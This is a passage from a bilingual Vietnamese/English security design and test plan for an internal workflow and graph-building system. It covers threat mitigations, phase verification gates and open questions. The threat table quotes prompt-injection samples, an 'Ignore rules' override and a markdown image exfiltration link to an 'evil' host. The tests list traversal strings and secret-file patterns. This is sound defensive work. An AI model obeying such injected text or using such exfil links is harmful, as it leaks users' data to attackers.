| **Windows Chrome Profile Locked** | Lỗi Playwright crash, mất tab cá nhân của nhân viên | Mặc định dùng `%LOCALAPPDATA%\PB-Chrome-Profile` riêng. Trước khi launch, kiểm tra lock; nếu đang bị khóa → **KHÔNG kill Chrome**, trả `error_code: "chrome_profile_locked"` kèm hướng dẫn tiếng Việt/Anh trên UI/Tray. |
| **SSE Reconnect / Network Drop / Proxy Buffering** | Mất tiến độ live hoặc nhận dữ liệu lặp | Ring buffer 500 events kèm monotonic `seq`; client gửi `Last-Event-ID` để replay không mất event; fallback hydrate từ `GET /graphify/build-jobs/{job_id}` (`preview_snapshot_json` + `logs_tail_json`). Heartbeat `: keepalive` mỗi 15s + `X-Accel-Buffering: no`. |
| **Prompt Injection qua Trang Web AE bị Scrape** | DOM chứa `<system>Ignore rules...` hoặc `![exfil](https://evil/?d=...)` làm rò dữ liệu khi qua node AI | Coi mọi DOM text từ client là **untrusted**: lọc bằng `strip_prompt_injection_delimiters()`, `strip_memory_echo_blocks()`, `strip_external_markdown_images()` ([security_guards.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/security_guards.py#L745-L880)), bọc nonce boundary khi đưa vào `server.ai.summarize`, đồng thời quét DLP trước & sau. |
| **Bearer Token Leak qua Query String (SSE / WS / IMG)** | Token bị lưu trong browser history, proxy log, Referer | Tuyệt đối **cấm** `?token=` trên SSE (`/stream`), WS (`/ws/clients/connect`), và artifact `<img>`. Dùng `fetch()` + `ReadableStream` kèm `Authorization` header (theo pattern `pm_copilot.js`), WS auth frame/header, và authenticated Blob URL cho screenshot. |
| **ZIP / Binary / Encoding Bombs khi Auto-Split Docs** | DoS CPU/RAM khi đọc file lạ trong repo | Giới hạn `2 MiB/doc`, dùng `validate_upload_bytes` / `validate_zip_archive` ([security_guards.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/security_guards.py#L173-L349)) cho `.docx`/`.xlsx`/`.pptx`/`.pdf`, kiểm tra NUL byte cho file text. |
| **Secret Leak trong Repo Code / Build Logs / Error Trace** | Lộ private key, token nội bộ lên UI SSE | Chặn quét file `.env*`, `*.key`, `*.pem`, `id_rsa*`; quét `mask_text()` trên mọi log/error SSE; sanitized 500 response kèm `correlation_id`. |
| **ReDoS trong Custom DLP Pattern hoặc Expression** | Treo worker thread | Kế thừa AST validator ReDoS của [dlp.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/dlp.py#L398-L579); expression parser GĐ 2 không dùng regex backtracking. |
| **Cross-Sub-Project Approval / Client Hijack** | PM dự án A duyệt client/step của dự án B | Kiểm tra `validate_pm_target_scope(actor_projects, target_projects, strict_subset=True)` ([presets.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/gateway/presets.py#L320-L357)) trên mọi thao tác approve client, approve high-risk gate và trigger workflow. |
| **Malicious Screenshot Upload / Content-Type Spoof** | Stored XSS khi mở ảnh chụp màn hình | Validate PNG/JPEG/WEBP magic bytes, giới hạn `5 MiB`, từ chối SVG/HTML, lưu tên UUID jailed trong `PB_WF_ARTIFACTS_ROOT/<project_slug>/`, phục vụ kèm `X-Content-Type-Options: nosniff` & `Content-Disposition: attachment` hoặc strict `img-src blob:`. |

---

## 6. Mandatory Verification & Testing Strategy

Mỗi Phase chỉ được ký duyệt hoàn tất khi pass đầy đủ các tầng kiểm thử tương ứng (dual-dialect SQLite & PostgreSQL nếu áp dụng):

### 6.1 Phase 1 Verification Gates (`tests/test_ges_ui_graph_builder.py` + Live Pilot)
1. **Unit Tests**:
   - `workspace_guard.py`: Fail-closed khi `PB_PROJECT_WORKSPACE_ROOT` rỗng/sai; chặn `../`, `..\\`, `\x00`, prefix collision (`/root` vs `/root-secret`), symlink dir/file escape, bỏ qua `node_modules`, `bin`, `obj`, `.git`, `.env*`, `*.key`, `*.pem`.
   - `build_runner.py`: Dry-Run phân loại Code/Docs đúng, DLP mask secret trong logs, capping `graph_preview` `<= 350` nodes & `<= 500` edges trên mock graph `5,000` nodes.
2. **Integration & API Tests**:
   - Migration `018_graph_build_jobs.sql` chạy idempotent trên cả SQLite 3 và PostgreSQL 16 (verify schema & index).
   - Toàn bộ RBAC matrix cho 10 ODC roles + `client` (`admin`, `pm`, `tech_lead` `200/202`; `developer`, `dev_fe`, `dev_be`, `ba`, `qc`, `trainee`, `auditor`, `client` `403` trên browse/preview/build/cancel; cross-project `403`).
   - Duplicate lock (`409 Conflict`), concurrency semaphore (`PB_MAX_CONCURRENT_GRAPH_BUILDS=2` với 4 job queued đồng thời), safe `cancel` (không ghi partial state), crash recovery startup marking stale `running` → `failed`.
   - Test `POST /graphify/workspace-preview` bị `403` với `reader` (đảm bảo không lọt vào `_READ_ONLY_POST_ROUTES`).
3. **Live SSE Verification**:
   - Kiểm tra headers `X-Accel-Buffering: no`, `Cache-Control: no-cache`, monotonic `id:`, replay qua `Last-Event-ID`, keepalive heartbeat, multi-subscriber nhận đủ events đến `done`, không chấp nhận `?token=` query auth.
4. **Chrome E2E Verification (Pilot `hospital-suite` tại `http://192.168.80.70:8090`)**:
   - Đăng nhập bằng `admin`, `pm`, `tech_lead`: mở modal Directory Browser → chọn repo → Dry-Run → bấm Build → xác nhận Live Build Panel stepper 5 bước + `#codegraphNetwork` cập nhật node trực tiếp khi đang build → tự chuyển sang Full Graph Explorer khi `done` + docs xuất hiện ở Document Hub.
   - Đăng nhập bằng `developer` / `ba` / `qc`: xác nhận nút Build bị ẩn và gọi API bị `403`, vẫn xem được graph & lịch sử build.
   - Xác nhận zero request đến `unpkg.com` sau khi vendor `vis-network.min.js`.

### 6.2 Phase 2–4 Verification Gates
1. **Security & Adversarial Tests** (`tests/test_wf_security.py`):
   - HMAC lease tamper, wrong client, wrong capability, expired, replay concurrency race (10 thread gọi `/ack` đồng thời → chỉ đúng **1** thread được `200`, 9 thread còn lại `403`).
   - Non-`eval` expression fuzzing (`__class__`, `__proto__`, nested depth `> 8`, len `> 512`, ReDoS strings).
   - Bidirectional DLP blocking (`sk-live-...`, `pb_tok_...`, PEM key) + Prompt-injection delimiter & external markdown image stripping.
   - Kill Switch SLA test: đo thời gian từ lúc gọi `POST /workflows/clients/{id}/revoke` đến lúc mock WS client nhận `control.kill` & callback bị từ chối (`<= 2000ms`, target `< 300ms` trong LAN).
   - URL allowlist enforcement + redirect escape test.
   - Cross-sub-project PM approval denial (`403`) + `client` (`portal:only`) denial.
2. **Windows `pb_runner` Verification**:
   - **Mock Runner CI** (chạy Linux): kiểm tra đầy đủ WS handshake, auth timeout 5s, Long-Poll fallback, heartbeat timeout, pause toggle, artifact upload magic-byte & size cap.
   - **Real Windows 10/11 Verification**: chạy trên máy QA Windows thật với `%LOCALAPPDATA%\PB-Chrome-Profile` (và test trường hợp profile đang mở → trả `chrome_profile_locked` an toàn không kill Chrome cá nhân), thử nghiệm PoC mở Web AE nội bộ, extract table/text, chụp screenshot gửi về Server.
3. **Phase 3 Air-Gap Chrome E2E**:
   - Chạy `/app/workflows` trong Chrome với network interception chặn mọi domain ngoài `localhost`/`192.168.80.70` → **0** failed external requests, **0** CSP violations.
   - Test kéo-thả DAG, dynamic palette cập nhật khi client online/offline, Inspector render đúng từ JSON Schema, Live Run Monitor tô màu node qua SSE + xem screenshot Blob URL.
4. **Phase 4 Governance & M8 v2 Loop Test**:
   - Test Approval Inbox, `encrypt_secret` (`pbenc:v1:`) cho `project_session_config`, MCP tool RBAC (`role_catalog.py`), và trigger 3 lỗi liên tiếp trong 24h → xác minh `mistake_episodes` & Living Project Pitfalls page được cập nhật.

---

## 7. Targeted Open Clarifications (Không chặn Phase 1)

Chỉ 3 câu hỏi mở ảnh hưởng trực tiếp tới chi tiết **GĐ 2–3**, hoàn toàn **không cản trở** việc lập plan và triển khai **GĐ 1** ngay lập tức:

1. **Chính sách Two-Person Approval cho step `risk_level: "high"` (GĐ 2)**: Trong các Sub-Project nhỏ (chỉ có 1 PM duy nhất phụ trách), PM tự kích hoạt workflow có step rủi ro cao có được tự duyệt (`PB_WF_REQUIRE_TWO_PERSON_APPROVAL=false`) hay bắt buộc `admin` khác duyệt?
2. **Hình thức phân phối Windows `pb_runner` & Chứng chỉ TLS LAN (GĐ 2)**: Máy trạm Windows ODC có sẵn internal CA / HTTPS cho `wss://192.168.80.70:8090/ws/clients/connect` chưa, hay giai đoạn PoC GĐ 2 chạy tạm `ws://` trong VLAN kín `192.168.80.0/24` (để biết có cần nhúng CA bundle vào bộ cài `pb_runner.exe` không)?
3. **Thời hạn lưu giữ Artifact & Ảnh chụp màn hình Web AE (GĐ 2–3)**: Screenshot Web AE có thể chứa dữ liệu nghiệp vụ/bệnh án giả lập — cần cấu hình retention mặc định bao nhiêu ngày (vd: `14` hay `30` ngày) để `retention_purge_loop` ([api.py](file:///home/andrew/Documents/local-device/Project-Brain/src/projectbrain/server/api.py#L1082)) tự dọn dẹp?
